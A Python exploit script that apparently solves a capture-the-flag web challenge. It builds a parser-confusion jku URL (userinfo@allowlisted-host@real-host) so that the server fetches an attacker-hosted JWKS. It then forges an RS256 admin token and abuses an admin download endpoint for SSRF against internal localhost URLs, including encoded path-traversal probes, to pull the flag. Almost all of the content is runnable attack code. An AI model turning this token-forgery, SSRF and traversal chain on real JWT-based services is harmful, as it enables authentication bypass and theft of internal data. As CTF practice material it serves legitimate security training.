#!/usr/bin/env python3
import argparse
import asyncio
import base64
import json
import logging
import os
import random
import re
import string
import time
from dataclasses import dataclass
from urllib.parse import urlsplit

import httpx
import jwt  # PyJWT
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization


FLAG_RE = re.compile(r"C2C\{[^}]+\}")


def b64url_uint(n: int) -> str:
    # unsigned int -> base64url without padding
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return base64.urlsafe_b64encode(b).decode().rstrip("=")


def rand_str(n=8) -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def gen_rsa_jwks(kid: str | None = None):
    kid = kid or f"k{rand_str(10)}"
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub = key.public_key().public_numbers()

    jwk = {
        "kty": "RSA",
        "use": "sig",
        "alg": "RS256",
        "kid": kid,
        "n": b64url_uint(pub.n),
        "e": b64url_uint(pub.e),
    }
    jwks = {"keys": [jwk]}

    priv_pem = key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=serialization.NoEncryption(),
    ).decode()

    return kid, priv_pem, jwks


def build_jku_bypass(public_jwks_url: str, mid_allowlisted: str = "localhost:5000", userinfo: str = "x"):
    """
    Make validator see mid_allowlisted, but requests goes to real host in public_jwks_url,
    by placing real host AFTER the last '@'.
    """
    u = urlsplit(public_jwks_url)
    if u.scheme not in ("http", "https"):
        raise ValueError("public_jwks_url must be http/https")

    if not u.netloc:
        raise ValueError("public_jwks_url must include host")

    # Keep path+query+fragment out (fragment not sent in HTTP anyway; keep it empty)
    path = u.path or "/"
    if u.query:
        path = f"{path}?{u.query}"

    if not path.endswith("jwks.json"):
        raise ValueError("public_jwks_url path (or query) must end with jwks.json")

    # Validator's buggy parser: takes string after FIRST '@' as "domain:port"
    # Client parser: typically uses host after LAST '@'
    # So: scheme://userinfo@MID_ALLOWLISTED@REAL_HOST/path
    return f"{u.scheme}://{userinfo}@{mid_allowlisted}@{u.netloc}{path}"


@dataclass
class RateLimiter:
    rps: float
    _last: float = 0.0
    _lock: asyncio.Lock = asyncio.Lock()

    async def wait(self):
        if self.rps <= 0:
            return
        min_interval = 1.0 / self.rps
        async with self._lock:
            now = time.monotonic()
            sleep_for = min_interval - (now - self._last)
            if sleep_for > 0:
                await asyncio.sleep(sleep_for)
            self._last = time.monotonic()


async def request_with_retry(client: httpx.AsyncClient, rl: RateLimiter, method: str, url: str, *,
                             retries: int, backoff: float, timeout: float, **kwargs) -> httpx.Response:
    last_exc = None
    for attempt in range(retries + 1):
        try:
            await rl.wait()
            resp = await client.request(method, url, timeout=timeout, **kwargs)
            return resp
        except (httpx.TimeoutException, httpx.TransportError) as e:
            last_exc = e
            await asyncio.sleep(backoff * (2 ** attempt))
    raise last_exc


async def main():
    ap = argparse.ArgumentParser(description="clicker_clicker solver (JKU bypass -> admin -> find flag)")
    ap.add_argument("--base-url", required=True, help="e.g. http://challenges.1pc.tf:30818")
    ap.add_argument("--public-jwks-url", help="Your publicly reachable https://.../jwks.json (Content-Type must be exactly application/json)")
    ap.add_argument("--mid-allowlisted", default="localhost:5000", help="Must pass validate_jku_url (default: localhost:5000)")
    ap.add_argument("--userinfo", default="x", help="userinfo stub for URL")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--retries", type=int, default=3)
    ap.add_argument("--backoff", type=float, default=0.5)
    ap.add_argument("--rate", type=float, default=3.0, help="global requests per second (0=off)")
    ap.add_argument("--concurrency", type=int, default=5)
    ap.add_argument("--proxy", default=None, help="http://127.0.0.1:8080")
    ap.add_argument("--no-verify-tls", action="store_true")
    ap.add_argument("--check", action="store_true", help="Only do admin-check, no SSRF download attempts")
    ap.add_argument("--prep-jwks", action="store_true", help="Only generate jwks.json + private key files, then exit")
    ap.add_argument("--outdir", default="out_clicker", help="Where to write jwks.json & private_key.pem")

    args = ap.parse_args()

    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(message)s")
    log = logging.getLogger("solver")

    os.makedirs(args.outdir, exist_ok=True)

    kid, priv_pem, jwks = gen_rsa_jwks()
    jwks_path = os.path.join(args.outdir, "jwks.json")
    priv_path = os.path.join(args.outdir, "private_key.pem")
    with open(jwks_path, "w", encoding="utf-8") as f:
        json.dump(jwks, f)
    with open(priv_path, "w", encoding="utf-8") as f:
        f.write(priv_pem)

    log.info(f"[+] Wrote {jwks_path} and {priv_path}")
    log.info("[i] Serve jwks.json publicly with Content-Type: application/json and URL ending with jwks.json")

    if args.prep_jwks:
        log.info("[DONE] --prep-jwks requested, exiting.")
        return

    if not args.public_jwks_url:
        raise SystemExit("[-] Missing --public-jwks-url (see section ##8 for the fastest way to expose jwks.json).")

    jku_bypass = build_jku_bypass(args.public_jwks_url, mid_allowlisted=args.mid_allowlisted, userinfo=args.userinfo)
    log.info(f"[+] Crafted bypass jku:\n    {jku_bypass}")

    now = int(time.time())
    payload = {
        "user_id": 1,
        "username": "admin",
        "is_admin": True,
        "jku": jku_bypass,
        "iat": now,
        "exp": now + 3600,
    }
    token = jwt.encode(payload, priv_pem, algorithm="RS256", headers={"kid": kid})
    headers = {"Authorization": f"Bearer {token}"}

    base = args.base_url.rstrip("/")
    verify = not args.no_verify_tls

    limits = httpx.Limits(max_keepalive_connections=args.concurrency, max_connections=args.concurrency)
    rl = RateLimiter(args.rate)
    proxy = args.proxy

    async with httpx.AsyncClient(verify=verify, limits=limits, proxies=proxy, follow_redirects=False) as client:
        # ADMIN CHECK
        log.info("[*] ADMIN CHECK: GET /api/admin/settings")
        r = await request_with_retry(
            client, rl, "GET", f"{base}/api/admin/settings",
            headers=headers, retries=args.retries, backoff=args.backoff, timeout=args.timeout
        )
        log.info(f"[ADMIN CHECK] status={r.status_code}")
        if r.status_code != 200:
            log.error("[!] Admin check failed. Paste this response for debugging:")
            log.error(r.text[:800])
            return
        log.info("[+] Admin access confirmed ✅")

        if args.check:
            log.info("[DONE] --check requested, stopping before SSRF/download attempts.")
            return

        # Candidate internal targets to try downloading via /api/admin/download
        candidates = [
            # common CTF sidecar patterns
            "http://127.0.0.1:8080/flag.txt",
            "http://127.0.0.1:8080/flag",
            "http://localhost:8080/flag.txt",
            "http://localhost:8080/flag",
            "http://127.0.0.1/flag.txt",
            "http://localhost/flag.txt",

            # just in case app/proxy exposes it
            "http://127.0.0.1:5000/flag.txt",
            "http://localhost:5000/flag.txt",

            # path traversal probes against /static (cheap)
            "http://127.0.0.1:5000/static/..%2f..%2fflag.txt",
            "http://127.0.0.1:5000/static/%2e%2e/%2e%2e/flag.txt",
            "http://127.0.0.1:5000/static/%252e%252e/%252e%252e/flag.txt",
        ]

        sem = asyncio.Semaphore(args.concurrency)

        async def try_one(i: int, url: str):
            async with sem:
                fn = f"grab_{i}_{rand_str(6)}.txt"
                body = {"url": url, "filename": fn, "title": f"t{i}", "type": "txt"}
                log.info(f"[*] Trying download #{i}: {url} -> {fn}")

                rr = await request_with_retry(
                    client, rl, "POST", f"{base}/api/admin/download",
                    headers={**headers, "Content-Type": "application/json"},
                    json=body,
                    retries=args.retries, backoff=args.backoff, timeout=args.timeout
                )

                if rr.status_code != 200:
                    log.info(f"[-] download failed status={rr.status_code} body={rr.text[:200]}")
                    return None

                try:
                    j = rr.json()
                except Exception:
                    log.info(f"[-] download returned non-json: {rr.text[:200]}")
                    return None

                file_path = j.get("file_path") or f"/static/{fn}"
                # fetch downloaded file
                fr = await request_with_retry(
                    client, rl, "GET", f"{base}{file_path}",
                    retries=args.retries, backoff=args.backoff, timeout=args.timeout
                )
                txt = fr.text
                m = FLAG_RE.search(txt)
                if m:
                    return m.group(0), url, file_path, txt[:200]
                return None

        tasks = [asyncio.create_task(try_one(i, u)) for i, u in enumerate(candidates, 1)]
        for fut in asyncio.as_completed(tasks):
            res = await fut
            if res:
                flag, src, path, preview = res
                log.info("[🎯] FLAG FOUND!")
                print(flag)
                log.info(f"[proof] source_url={src} saved_as={path} preview={preview!r}")
                for t in tasks:
                    t.cancel()
                return

        log.error("[!] No flag found in candidate list.")
        log.error("    Paste your solver output; we will adjust candidate URLs based on evidence (errors/status).")


if __name__ == "__main__":
    asyncio.run(main())

